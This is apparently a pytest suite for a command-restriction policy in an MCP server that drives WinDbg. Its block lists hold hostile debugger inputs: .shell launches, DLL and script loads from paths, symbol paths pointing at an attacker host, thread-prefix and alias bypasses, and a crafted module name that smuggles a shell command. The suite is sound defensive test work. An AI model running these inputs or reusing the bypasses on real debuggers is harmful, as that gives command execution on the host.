"""Restricted command mode (--restrict-commands): what it refuses and what it lets through."""

from __future__ import annotations

import random
import re
import time

import pytest
from mcp.shared.exceptions import MCPError
from mcp.types import CallToolRequestParams

from mcp_windbg import command_policy
from mcp_windbg import server as server_module
from mcp_windbg.command_policy import (
    CommandPolicyError,
    check_command,
    check_connection_string,
    check_local_path,
    check_symbols_path,
)

BLOCKED = [
    ".shell calc",
    ".SHELL -ci \"!peb\" findstr x",
    ".create C:\\evil.exe",
    ".attach 0n1234",
    ".dbgdbg",
    ".server tcp:port=5005",
    ".remote session",
    ".netuse /a \\\\host\\share",
    ".load C:\\evil.dll",
    ".loadby sos clr",
    ".setdll C:\\evil.dll",
    ".scriptload C:\\evil.js",
    ".scriptrun C:\\evil.js",
    ".opendump \\\\attacker\\share\\x.dmp",
    ".ocommand MYCMD:",
    ".writemem C:\\Users\\me\\x.exe 0x1000 L0x100",
    ".dump /ma C:\\out.dmp",
    ".dumpcab -a C:\\out.cab",
    ".logopen C:\\out.txt",
    ".logappend C:\\out.txt",
    ".write_cmd_hist C:\\out.txt",
    ".kdfiles C:\\map.ini",
    ".send_file C:\\x \\\\target\\x",
    ".foreach (t {lm1m}) {.echo t}",
    ".sympath \\\\attacker\\share",
    ".sympath+ srv*https://attacker.example/sym",
    ".symfix \\\\attacker\\cache",
    ".srcpath \\\\attacker\\src",
    ".extpath C:\\evil",
    ".cordll -lp C:\\evil",
    "$<C:\\script.txt",
    "$$><C:\\script.txt",
    "$$>a<C:\\script.txt arg",
    "!C:\\evil\\ext.cmd",
    "!\\\\attacker\\share\\ext.cmd",
    "as x .she",
    "aS x .she",
    "r $.u0 = .she",
    "$u0ll calc",
    "dx Debugger.Utility.Control.ExecuteCommand(\".sh\" + \"ell calc\")",
    "dx @$debuggerRootNamespace.Debugger.Utility.FileSystem.CreateFile(\"C:\\\\x\")",
    # Nested in another command: still refused.
    "kb; .shell calc",
    "kb\n.shell calc",
    ".if (1) { .shell calc }",
    "bp kernel32!CreateFileW \".shell calc; g\"",
    "~*e .shell calc",
    # Commands that open a file at a chosen path, a share included.
    ".readmem \\\\attacker\\share\\x 0 L1",
    "lsf \\\\attacker\\share\\a.c",
    "lsf- a.c",
    ".cmdtree \\\\attacker\\share\\tree.txt",
    ".nvload \\\\attacker\\share\\x.natvis",
    ".dml_start \\\\attacker\\share\\x.dml",
    ".settings save C:\\Users\\me\\x.xml",
    ".settings load \\\\attacker\\share\\x.xml",
    # A path argument with no space before it.
    ".sympath+\\\\attacker\\share",
    ".sympath\"\\\\attacker\\share\"",
    # Aliases defined behind a prefix that runs a command.
    "~0e aS x .she",
    "!for_each_module as x y",
    # A command glued to its ~<thread>e prefix, with no space before it.
    "~0e.shell cmd /c echo policy-bypass",
    "~0E.shell calc",
    "~*e.shell calc",
    "~.e.shell calc",
    "~#e.load C:\\evil.dll",
    "~12e.loadby sos clr",
    "~[@$tid]e.shell calc",
    "~~[1a4]e.shell calc",
    "~0 e.shell calc",
    "~1ee.shell calc",
    "~0e!C:\\evil\\ext.cmd",
    "~0e!\\\\attacker\\share\\ext.cmd",
    "~0eas x .she",
    "~0e$$<C:\\script.txt",
    "~0e~1e.shell calc",
    "kb;~0e.shell calc",
    "bp kernel32!CreateFileW \"~0e.shell calc\"",
    ".if (1) {~0e.shell calc}",
    # Extension loops that substitute target metadata into the command.
    "!for_each_module .echo @#ImageName",
    "!ext.for_each_module .echo @#ImageName",
    "!EXT.FOR_EACH_MODULE .echo @#ModuleName",
    "!for_each_function -m:nt -p:* -c:.echo @#SymbolName",
    "!for_each_local .echo @#Local",
    "!for_each_frame kb",
    "~0e!for_each_module .echo @#ImageName",
    # The dx objects reached through a variable.
    "dx @$u = Debugger.Utility",
    "dx @$u.FileSystem.CreateFile(\"C:\\\\x\")",
]

ALLOWED = [
    "kb",
    "k 20",
    "lm",
    "lmvm ntdll",
    "!analyze -v",
    "!peb",
    "!process 0 0",
    "!heap -p -a 0x1234",
    "dt nt!_EPROCESS",
    "dt ntdll!_PEB @$peb",
    "u kernel32!CreateFileW",
    ".lastevent",
    ".reload /f",
    ".ecxr",
    ".frame 2",
    ".sympath",
    ".srcpath",
    ".exr -1",
    ".cordll -ve -u -l",
    ".servers",
    ".echo hello",
    "~*k",
    "dx @$curprocess.Threads",
    "bp kernel32!CreateFileW",
    "g",
    "r rax",
    "r $t0 = 5",
    "da poi(@rsp)",
    "!sym noisy",
    ".symfix",
    ".symfix+",
    ".sympath;kb",
    "lsa @rip",
    "dx Debugger.Sessions",
    # Thread prefixes running ordinary commands.
    "~0e kb",
    "~*e !clrstack",
    "~0ek",
    "~*ekb",
    "~[@$tid]e r",
    "~0s",
    "~~[1a4]s",
    "~1e .echo areas",
]


@pytest.mark.parametrize("command", BLOCKED)
def test_blocked_commands_are_refused(command):
    with pytest.raises(CommandPolicyError, match="--restrict-commands"):
        check_command(command)


@pytest.mark.parametrize("command", ALLOWED)
def test_ordinary_analysis_commands_are_allowed(command):
    check_command(command)


# A thread prefix with the command glued to it is read with a break after every
# possible e at once (_readings). The old reading per offset made a long run of
# e's quadratic, and the check runs on the event loop every session shares.
LONG = 200_000


@pytest.mark.parametrize("command, refused", [
    ("~" + "e" * LONG + ".shell calc", True),
    ("~0" + "e" * LONG + " kb", False),
    ("~0" + "E" * LONG + "!C:\\evil\\ext.cmd", True),
    ("~e" * LONG + ".shell calc", True),
    ("~e" * LONG + "k", False),
    ("~[" * LONG + "e kb", False),
    ("~~[" * LONG + "]e.shell calc", True),
    ("~[e" * LONG + "]e kb", False),
    ("~e!" * LONG + "k", False),
    # Rules whose token runs to the end of a segment: every start used to scan it.
    ('!"' * LONG + "!C:\\evil.cmd", True),
    ("!(" * LONG, False),
    (".cordll " * LONG + "-lp C:\\evil", True),
    (".cordll " * LONG, False),
    # A thread spec skips the whitespace after its ``]``: once per command, not once per ``~``.
    ("~[" * 20_000 + "]" + " " * 40_000 + "k", False),
    ("~[" * 20_000 + "]" + " " * 40_000 + "e.shell calc", True),
    ("~" + " " * LONG + "~" + " " * LONG + "k", False),
], ids=["e-run-shell", "e-run-kb", "E-run-ext-path", "many-prefixes-shell", "many-prefixes-k",
        "unclosed-brackets", "nested-brackets-shell", "bracketed-e-run-kb", "many-prefixes-bang",
        "quoted-bangs-ext-path", "bracketed-bangs", "cordll-run-lp", "cordll-run",
        "bracket-then-spaces", "bracket-then-spaces-shell", "tilde-spaces"])
def test_long_commands_are_checked_in_linear_time(command, refused):
    started = time.perf_counter()
    if refused:
        with pytest.raises(CommandPolicyError, match="--restrict-commands"):
            check_command(command)
    else:
        check_command(command)
    # Linear work on a few hundred thousand characters takes well under a
    # second; the per-offset readings took hours on the first of these.
    assert time.perf_counter() - started < 5


def test_the_second_reading_keeps_a_path_after_a_later_prefix_whole():
    # The second offset falls inside the extension path; a space there would
    # cut it before the "/" the extension-path rule needs.
    with pytest.raises(CommandPolicyError, match="extension from a path"):
        check_command("~0e!x~e/y.dll")


def _per_offset_readings(command):
    """The readings before #177's review: one per thread-prefix offset."""
    yield command
    for offset in command_policy._thread_command_starts(command):
        yield command[:offset] + " " + command[offset:]


def _refused(readings):
    try:
        for reading in readings:
            command_policy._check_reading(reading)
    except CommandPolicyError:
        return True
    return False


def test_one_combined_reading_refuses_whatever_a_reading_per_offset_refused():
    # Outside a ~[...] expression a break lands only after an e of a thread
    # spec, so it never splits a command another offset exposed. Inside the
    # brackets cdb evaluates an expression and runs no command, so they are
    # left out of the alphabet here.
    rng = random.Random(177)
    alphabet = ["~", "e", "E", "0", "*", ".", "#", " ", ";", "!", "/", "x",
                ".shell", ".load", "as ", "lsf", "$<", "!C:\\x"]
    for _ in range(20_000):
        command = "".join(rng.choice(alphabet) for _ in range(rng.randint(1, 12)))
        if _refused(_per_offset_readings(command)):
            assert _refused(command_policy._readings(command)), command


@pytest.mark.parametrize("pattern, reason_prefix", [
    (re.compile(command_policy._START + r"![^\s;]*[\\/:]"), "it loads a debugger extension from a path"),
    (re.compile(command_policy._START + r"\.cordll\b[^;\n]*-lp\b", re.IGNORECASE),
     "loading a CLR debugging DLL"),
], ids=["extension-path", "cordll-lp"])
def test_first_start_rules_refuse_what_the_single_pattern_refused(pattern, reason_prefix):
    rule = next(r for r, reason in command_policy._RULES if reason.startswith(reason_prefix))
    rng = random.Random(255)
    alphabet = ["!", '"', "(", " ", ";", "\n", "/", "\\", ":", "x", ".cordll", ".CORDLL", "-lp",
                "-lpx", "e", "~"]
    for _ in range(20_000):
        command = "".join(rng.choice(alphabet) for _ in range(rng.randint(1, 10)))
        assert (pattern.search(command) is None) == (rule.search(command) is None), command


def test_thread_spec_scanner_matches_the_pattern():
    rng = random.Random(170)
    alphabet = "~eE0aZ`'*.#[] \t\n;!\u0130\u0131\u017f\u212a\u00e9\u3000\x1c"
    for _ in range(20_000):
        command = "~" + "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 12)))
        next_close = [-1] * (len(command) + 1)
        next_space = [len(command)] * (len(command) + 1)
        for i in range(len(command) - 1, -1, -1):
            next_close[i] = i if command[i] == "]" else next_close[i + 1]
            next_space[i] = next_space[i + 1] if command[i].isspace() else i
        for tilde in (i for i, c in enumerate(command) if c == "~"):
            assert command_policy._thread_spec_end(command, tilde, next_close, next_space) == \
                command_policy._THREAD_SPEC.match(command, tilde).end(), (command, tilde)


@pytest.mark.parametrize("path", [
    r"\\attacker\share\x.dmp",
    "//attacker/share/x.dmp",
    r"\\?\UNC\attacker\share\x.dmp",
    "https://attacker.example/x.dmp",
    "file://attacker/share/x.dmp",
    r'"\\attacker\share\x.dmp"',
    r"\??\UNC\attacker\share\x.dmp",
])
def test_network_paths_are_refused(path):
    with pytest.raises(CommandPolicyError, match="network paths"):
        check_local_path(path, "dump_path")


@pytest.mark.parametrize("path", [
    r"C:\dumps\app.dmp",
    r"\\?\C:\very\long\path\app.dmp",
    r"\\.\C:\dumps\app.dmp",
    r"\??\C:\dumps\app.dmp",
    r"dumps\app.dmp",
    None,
    "",
])
def test_local_paths_are_allowed(path):
    check_local_path(path, "dump_path")


@pytest.mark.parametrize("symbols", [
    r"\\attacker\symbols",
    r"C:\sym;\\attacker\symbols",
    r"srv*C:\cache*https://attacker.example/symbols",
    r"cache*\\attacker\cache",
])
def test_network_symbol_paths_are_refused(symbols):
    with pytest.raises(CommandPolicyError, match="symbols_path"):
        check_symbols_path(symbols)


@pytest.mark.parametrize("symbols", [None, "", r"C:\build\out", r"C:\a;D:\b", r"cache*C:\cache"])
def test_local_symbol_paths_are_allowed(symbols):
    check_symbols_path(symbols)


@pytest.mark.parametrize("connection", [
    "npipe:server=attacker,pipe=dbg",
    "NPIPE:Pipe=dbg,Server=attacker.example",
    "spipe:proto=tls,certuser=me,server=attacker,pipe=dbg",
    r"com:pipe,port=\\attacker\pipe\com_1,resets=0",
])
def test_pipes_on_other_machines_are_refused(connection):
    with pytest.raises(CommandPolicyError, match="named pipe"):
        check_connection_string(connection)


@pytest.mark.parametrize("connection", [
    None,
    "tcp:Port=5005,Server=192.168.0.100",
    "npipe:server=localhost,pipe=dbg",
    r"com:pipe,port=\\.\pipe\com_1,resets=0,reconnect",
    "net:port=50000,key=1.2.3.4",
])
def test_tcp_kdnet_and_local_pipes_are_allowed(connection):
    check_connection_string(connection)


# -- Server integration -------------------------------------------------------


class _RecordingSession:
    is_live_session = False

    def __init__(self, **kwargs):
        self.commands: list[str] = []
        _RecordingSession.last = self

    def send_command(self, command, timeout=None):
        self.commands.append(command)
        return [f"OUT:{command}"]


@pytest.fixture
def anyio_backend():
    return "asyncio"


@pytest.fixture
def make_handler(monkeypatch):
    monkeypatch.setattr(server_module, "_sessions", {})
    monkeypatch.setattr(server_module, "CDBSession", _RecordingSession)
    monkeypatch.setattr(server_module, "KDSession", _RecordingSession)

    def _factory(restrict_commands, init_commands=None):
        captured = {}
        real_server = server_module.Server

        def record_handlers(*args, **kwargs):
            captured.update(kwargs)
            return real_server(*args, **kwargs)

        monkeypatch.setattr(server_module, "Server", record_handlers)
        server_module._create_server(
            init_commands=init_commands, restrict_commands=restrict_commands
        )
        return captured["on_call_tool"]

    return _factory


async def _call(handler, name, arguments):
    return await handler(None, CallToolRequestParams(name=name, arguments=arguments))


async def _open_dump(handler):
    result = await _call(handler, "open_cdb_dump", {"dump_path": r"C:\dumps\app.dmp"})
    return result.content[0].text.split("session_id: ", 1)[1].split()[0]


@pytest.mark.anyio
@pytest.mark.parametrize("tool", ["run_cdb_command", "run_kd_command"])
async def test_restricted_server_refuses_blocked_command(make_handler, tool):
    handler = make_handler(restrict_commands=True)
    with pytest.raises(MCPError, match="--restrict-commands"):
        # Refused before the session is looked up, so no session is needed.
        await _call(handler, tool, {"session_id": "cdb-unknown", "command": ".shell calc"})


@pytest.mark.anyio
async def test_restricted_server_runs_ordinary_commands(make_handler):
    handler = make_handler(restrict_commands=True)
    session_id = await _open_dump(handler)
    result = await _call(handler, "run_cdb_command", {"session_id": session_id, "command": "kb"})
    assert "OUT:kb" in result.content[0].text


@pytest.mark.anyio
async def test_unrestricted_server_passes_any_command(make_handler):
    handler = make_handler(restrict_commands=False)
    session_id = await _open_dump(handler)
    await _call(handler, "run_cdb_command", {"session_id": session_id, "command": ".shell -? x"})
    assert _RecordingSession.last.commands[-1] == ".shell -? x"


@pytest.mark.anyio
@pytest.mark.parametrize("tool, arguments", [
    ("open_cdb_dump", {"dump_path": r"\\attacker\share\x.dmp"}),
    ("open_kd_dump", {"dump_path": r"\\attacker\share\MEMORY.DMP"}),
    ("list_dumps", {"directory_path": r"\\attacker\share"}),
    ("open_cdb_dump", {"dump_path": r"C:\dumps\app.dmp", "symbols_path": r"\\attacker\sym"}),
    ("open_cdb_remote", {"connection_string": "tcp:Port=5005,Server=host",
                         "symbols_path": "srv*https://attacker.example"}),
    ("open_kd_session", {"connection_string": "net:port=50000,key=1.2.3.4",
                         "symbols_path": r"\\attacker\sym"}),
    ("open_cdb_remote", {"connection_string": "npipe:server=attacker,pipe=dbg"}),
    ("open_kd_session", {"connection_string": r"com:pipe,port=\\attacker\pipe\com_1"}),
])
async def test_restricted_server_refuses_network_paths(make_handler, tool, arguments):
    handler = make_handler(restrict_commands=True)
    with pytest.raises(MCPError, match="--restrict-commands"):
        await _call(handler, tool, arguments)


@pytest.mark.anyio
@pytest.mark.parametrize("command", [
    "!for_each_module .echo @#ImageName",
    "!ext.for_each_module .echo @#ImageName",
])
async def test_module_metadata_never_reaches_a_command(make_handler, command):
    """The image name comes from the dump, and the debugger substitutes it into
    the command text before parsing it. A dump whose module is named like this
    one turns the harmless .echo into .shell, so the loop never reaches the
    debugger, whatever the modules are called."""
    crafted_image = "C:\\x; .shell calc; .echo x.dll"
    expanded = command.split(" ", 1)[1].replace("@#ImageName", crafted_image)
    with pytest.raises(CommandPolicyError):
        check_command(expanded)  # what the debugger would run per module

    handler = make_handler(restrict_commands=True)
    session_id = await _open_dump(handler)
    sent = list(_RecordingSession.last.commands)
    with pytest.raises(MCPError, match="--restrict-commands"):
        await _call(handler, "run_cdb_command", {"session_id": session_id, "command": command})
    assert _RecordingSession.last.commands == sent


@pytest.mark.anyio
async def test_init_commands_are_operator_config_and_not_restricted(make_handler):
    handler = make_handler(restrict_commands=True, init_commands=[r".load C:\ext\mine.dll"])
    await _open_dump(handler)
    assert _RecordingSession.last.commands[0] == r".load C:\ext\mine.dll"
